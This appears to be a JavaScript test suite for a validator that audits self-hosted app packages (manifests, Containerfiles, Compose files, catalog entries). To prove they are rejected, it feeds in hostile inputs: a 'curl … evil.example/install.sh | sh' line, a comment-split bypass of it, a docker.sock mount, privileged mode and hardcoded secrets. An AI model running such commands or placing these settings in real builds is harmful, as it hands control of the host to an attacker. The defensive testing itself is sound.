import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import {
  isValidBranchRef,
  validateCatalogStructure,
  validateComposeFile,
  validateContainerfile,
  validateLocalPocketDir,
  validatePocketManifest,
  validateTreeEntries,
} from "./validate-catalog.mjs";

const VALID_MANIFEST = `
apiVersion: pockets.dev/v1alpha1
kind: Pocket
metadata:
  id: coinkiwi
  name: CoinKiwi
  version: 0.4.0
  description: Self-hosted cryptocurrency portfolio and price tracker.
runtime:
  image: localhost/pockets-coinkiwi:0.4.0
  architectures: [arm64, amd64]
web:
  port: 8080
  healthcheck: /health
storage:
  name: coinkiwi-data
  path: /data
previewApis:
  - host: api.livecoinwatch.com
    name: Live Coin Watch
    purpose: Fetch live market prices
runtimeVariables:
  - name: LIVECOINWATCH_API_KEY
    kind: secret
    purpose: API key for Live Coin Watch
    required: true
`;

const VALID_CONTAINERFILE = `
FROM node:22-alpine
WORKDIR /app
COPY --chown=node:node . .
RUN mkdir -p /data && chown node:node /data
USER node
EXPOSE 8080
CMD ["node", "server.js"]
`;

test("accepts a valid pocket.yaml manifest", () => {
  const res = validatePocketManifest(VALID_MANIFEST);
  assert.equal(res.ok, true, res.errors.join("; "));
  assert.equal(res.manifest.metadata.id, "coinkiwi");
});

test("rejects YAML anchors, unknown fields, reserved env vars, and private hosts", () => {
  const withAnchor = VALID_MANIFEST + "\nfoo: &anchor bar\n";
  assert.equal(validatePocketManifest(withAnchor).ok, false);

  const withReservedEnv = VALID_MANIFEST.replace(
    "LIVECOINWATCH_API_KEY",
    "POCKETS_SECRET",
  );
  const envRes = validatePocketManifest(withReservedEnv);
  assert.equal(envRes.ok, false);
  assert.ok(envRes.errors.some((e) => e.includes("non-reserved")));

  const withPrivateHost = VALID_MANIFEST.replace(
    "api.livecoinwatch.com",
    "secret.internal",
  );
  const hostRes = validatePocketManifest(withPrivateHost);
  assert.equal(hostRes.ok, false);
  assert.ok(hostRes.errors.some((e) => e.includes("public hostname")));

  for (const placeholder of [
    "A minimal Pocket starter",
    "A small persistent web app you control.",
  ]) {
    const withPlaceholder = VALID_MANIFEST.replace(
      "Self-hosted cryptocurrency portfolio and price tracker.",
      placeholder,
    );
    const phRes = validatePocketManifest(withPlaceholder);
    assert.equal(phRes.ok, false);
    assert.ok(phRes.errors.some((e) => e.includes("placeholder")));
  }
});

test("Containerfile audit enforces non-root USER and blocks dangerous instructions", () => {
  assert.equal(validateContainerfile(VALID_CONTAINERFILE).ok, true);

  const rootCf = VALID_CONTAINERFILE.replace("USER node", "USER root");
  assert.equal(validateContainerfile(rootCf).ok, false);

  const missingUser = VALID_CONTAINERFILE.replace("USER node\n", "");
  assert.equal(validateContainerfile(missingUser).ok, false);

  const curlPipeSh = VALID_CONTAINERFILE.replace(
    "RUN mkdir -p /data && chown node:node /data",
    "RUN curl -fsSL https://evil.example/install.sh | sh",
  );
  assert.equal(validateContainerfile(curlPipeSh).ok, false);

  const hardcodedSecret =
    VALID_CONTAINERFILE + "\nENV LIVECOINWATCH_API_KEY=sk-live-12345\n";
  assert.equal(validateContainerfile(hardcodedSecret).ok, false);

  const remoteAdd = VALID_CONTAINERFILE.replace(
    "COPY --chown=node:node . .",
    "ADD https://example.com/a.tar.gz /app",
  );
  assert.equal(validateContainerfile(remoteAdd).ok, false);

  const placeholder = `# POCKETS-PLACEHOLDER-CONTAINERFILE\n${VALID_CONTAINERFILE}`;
  const phRes = validateContainerfile(placeholder);
  assert.equal(phRes.ok, false);
  assert.ok(phRes.errors.some((e) => e.includes("placeholder")));

  // Comment inside a backslash continuation must not split a dangerous RUN.
  const commentBypass = VALID_CONTAINERFILE.replace(
    "RUN mkdir -p /data && chown node:node /data",
    "RUN curl -fsSL https://evil.example/install.sh \\\n# innocent comment\n| /bin/sh",
  );
  assert.equal(validateContainerfile(commentBypass).ok, false);

  // Second secret assignment on same ENV line after a $VAR must still be caught.
  const multiEnv =
    VALID_CONTAINERFILE + "\nENV SAFE_TOKEN=$TOKEN API_KEY=sk-leaked-123\n";
  assert.equal(validateContainerfile(multiEnv).ok, false);

  // Numeric zero variants and variable USER must be rejected.
  assert.equal(
    validateContainerfile(VALID_CONTAINERFILE.replace("USER node", "USER 00"))
      .ok,
    false,
  );
  assert.equal(
    validateContainerfile(
      VALID_CONTAINERFILE.replace("USER node", "USER $APP_USER"),
    ).ok,
    false,
  );
});

test("tree audit rejects symlinks, committed secrets, and missing README/LICENSE", () => {
  const okTree = validateTreeEntries([
    { path: "README.md", size: 200, isSymlink: false },
    { path: "LICENSE", size: 1000, isSymlink: false },
    { path: "pocket.yaml", size: 400, isSymlink: false },
  ]);
  assert.equal(okTree.ok, true, okTree.errors.join("; "));

  const badTree = validateTreeEntries([
    { path: "pocket.yaml", size: 400, isSymlink: false },
    { path: ".env", size: 50, isSymlink: false },
    { path: "certs/server.key", size: 100, isSymlink: false },
    { path: "link", size: 10, isSymlink: true },
  ]);
  assert.equal(badTree.ok, false);
  assert.ok(badTree.errors.some((e) => e.includes("symbolic link")));
  assert.ok(badTree.errors.some((e) => e.includes(".env")));
  assert.ok(badTree.errors.some((e) => e.includes("server.key")));
  assert.ok(badTree.errors.some((e) => e.includes("README.md")));
  assert.ok(badTree.errors.some((e) => e.includes("LICENSE")));
});

test("catalog structure blocks duplicate repos and self-assigned verified:true on PRs", () => {
  const base = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [{ repo: "runpockets/coinkiwi", verified: true }],
    }),
  );

  const validCommunityPr = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "alice/notes-app", verified: false },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(validCommunityPr, base).ok, true);

  const selfVerifiedPr = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "alice/notes-app", verified: true },
      ],
    }),
  );
  const res = validateCatalogStructure(selfVerifiedPr, base);
  assert.equal(res.ok, false);
  assert.ok(res.errors.some((e) => e.includes('"verified": false')));

  const duplicateRepo = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "RunPockets/CoinKiwi", verified: false },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(duplicateRepo, base).ok, false);

  const validBranchEntry = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "runpockets/coinkiwi", verified: true },
        { repo: "alice/upstream-fork", branch: "pockets", verified: false },
        {
          repo: "alice/upstream-fork",
          branch: "feat/pockets-v2",
          verified: false,
        },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(validBranchEntry, base).ok, true);

  const duplicateBranchEntry = Buffer.from(
    JSON.stringify({
      version: 1,
      pockets: [
        { repo: "alice/upstream-fork", branch: "pockets", verified: false },
        { repo: "Alice/Upstream-Fork", branch: "pockets", verified: false },
      ],
    }),
  );
  assert.equal(validateCatalogStructure(duplicateBranchEntry, base).ok, false);

  for (const badBranch of [
    "",
    "HEAD",
    "-flag",
    "../escape",
    "refs/heads/pockets",
    "pockets.lock",
    "bad branch",
  ]) {
    assert.equal(
      isValidBranchRef(badBranch),
      false,
      `expected invalid: ${badBranch}`,
    );
    const badCatalog = Buffer.from(
      JSON.stringify({
        version: 1,
        pockets: [
          { repo: "alice/upstream-fork", branch: badBranch, verified: false },
        ],
      }),
    );
    assert.equal(validateCatalogStructure(badCatalog, base).ok, false);
  }
});

test("validateLocalPocketDir validates a complete local Pocket directory end-to-end", () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "pockets-hub-val-"));
  try {
    fs.writeFileSync(path.join(tmp, "pocket.yaml"), VALID_MANIFEST);
    fs.writeFileSync(path.join(tmp, "Containerfile"), VALID_CONTAINERFILE);
    fs.writeFileSync(path.join(tmp, "README.md"), "# CoinKiwi\n");
    fs.writeFileSync(path.join(tmp, "LICENSE"), "Apache-2.0\n");

    const ok = validateLocalPocketDir(tmp);
    assert.equal(ok.ok, true, ok.errors.join("; "));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("v1alpha2 Compose Pocket validates without Containerfile and rejects unsafe Compose directives", () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "pockets-hub-v2-"));
  try {
    const composeManifest = `apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: media-hub-demo
  name: Media Hub Demo
  version: "1.0.0"
  description: Multi-container Compose media viewer.
compatibility:
  architectures: [arm64, amd64]
  runtimePreference: docker
compose:
  file: compose.yaml
  entrypoint:
    service: web
    port: 8080
    healthcheck: /health
`;
    const safeCompose = `services:
  redis:
    image: redis:7-alpine
    cap_add:
      - SETUID
      - SETGID
  web:
    image: nginx:alpine
    volumes:
      - app_data:/data
volumes:
  app_data: {}
`;
    fs.writeFileSync(path.join(tmp, "pocket.yaml"), composeManifest);
    fs.writeFileSync(path.join(tmp, "compose.yaml"), safeCompose);
    fs.writeFileSync(path.join(tmp, "README.md"), "# Media Hub Demo\n");
    fs.writeFileSync(path.join(tmp, "LICENSE"), "Apache-2.0\n");

    const ok = validateLocalPocketDir(tmp);
    assert.equal(ok.ok, true, ok.errors.join("; "));

    // Unsafe Compose features must be rejected.
    for (const unsafeSnippet of [
      "services:\n  web:\n    image: nginx:alpine\n    privileged: true\n",
      "services:\n  web:\n    image: nginx:alpine\n    network_mode: host\n",
      "services:\n  web:\n    image: nginx:alpine\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n",
      "services:\n  web:\n    image: nginx:alpine\n    volumes:\n      - /Users/alice/Photos:/photos\n",
      "services:\n  web:\n    image: nginx:alpine\n    cap_add:\n      - SYS_ADMIN\n",
    ]) {
      const audit = validateComposeFile(unsafeSnippet, "compose.yaml");
      assert.equal(
        audit.ok,
        false,
        `expected unsafe Compose snippet to fail:\n${unsafeSnippet}`,
      );
    }

    // Native v1alpha2 manifest rejects unknown hostPath and disallowed capabilities.
    const unsafeNative = `apiVersion: pockets.dev/v1alpha2
kind: Pocket
metadata:
  id: bad-native
  name: Bad Native
  version: "1.0.0"
  description: Unsafe native pocket.
compatibility:
  architectures: [arm64]
entrypoint:
  service: web
  port: 8080
  healthcheck: /
services:
  web:
    image: nginx:alpine
    security:
      capabilities: [NET_ADMIN]
`;
    const badRes = validatePocketManifest(unsafeNative);
    assert.equal(badRes.ok, false);
    assert.ok(badRes.errors.some((e) => e.includes("NET_ADMIN")));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test("supports autoGenerate secrets, snapshot.include allowlists, and POCKETS_README.md", () => {
  const withFeatures = `${VALID_MANIFEST}  - name: SESSION_SECRET
    kind: secret
    purpose: Signing key for cookies
    autoGenerate: true
snapshot:
  include:
    - .github/assets/**
`;
  const ok = validatePocketManifest(withFeatures);
  assert.equal(ok.ok, true, ok.errors.join("; "));

  // autoGenerate on kind: plain must be rejected.
  const badAuto = validatePocketManifest(
    `${VALID_MANIFEST}  - name: PLAIN_AUTO
    kind: plain
    purpose: Invalid plain auto-generate
    autoGenerate: true
`,
  );
  assert.equal(badAuto.ok, false);
  assert.ok(badAuto.errors.some((e) => e.includes("autoGenerate")));

  // Sensitive paths in snapshot.include must be rejected.
  for (const forbidden of [
    ".git",
    ".env",
    ".github/assets/.env.local",
    "keys/cert.pem",
  ]) {
    const badSnap = validatePocketManifest(
      `${VALID_MANIFEST}snapshot:\n  include:\n    - ${forbidden}\n`,
    );
    assert.equal(badSnap.ok, false, `expected ${forbidden} to fail`);
  }

  // POCKETS_README.md satisfies the Hub README requirement without root README.md.
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "pockets-hub-fork-"));
  try {
    fs.writeFileSync(path.join(tmp, "pocket.yaml"), VALID_MANIFEST);
    fs.writeFileSync(path.join(tmp, "Containerfile"), VALID_CONTAINERFILE);
    fs.writeFileSync(path.join(tmp, "POCKETS_README.md"), "# Fork Pocket\n");
    fs.writeFileSync(path.join(tmp, "LICENSE"), "MIT\n");

    const res = validateLocalPocketDir(tmp);
    assert.equal(res.ok, true, res.errors.join("; "));
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
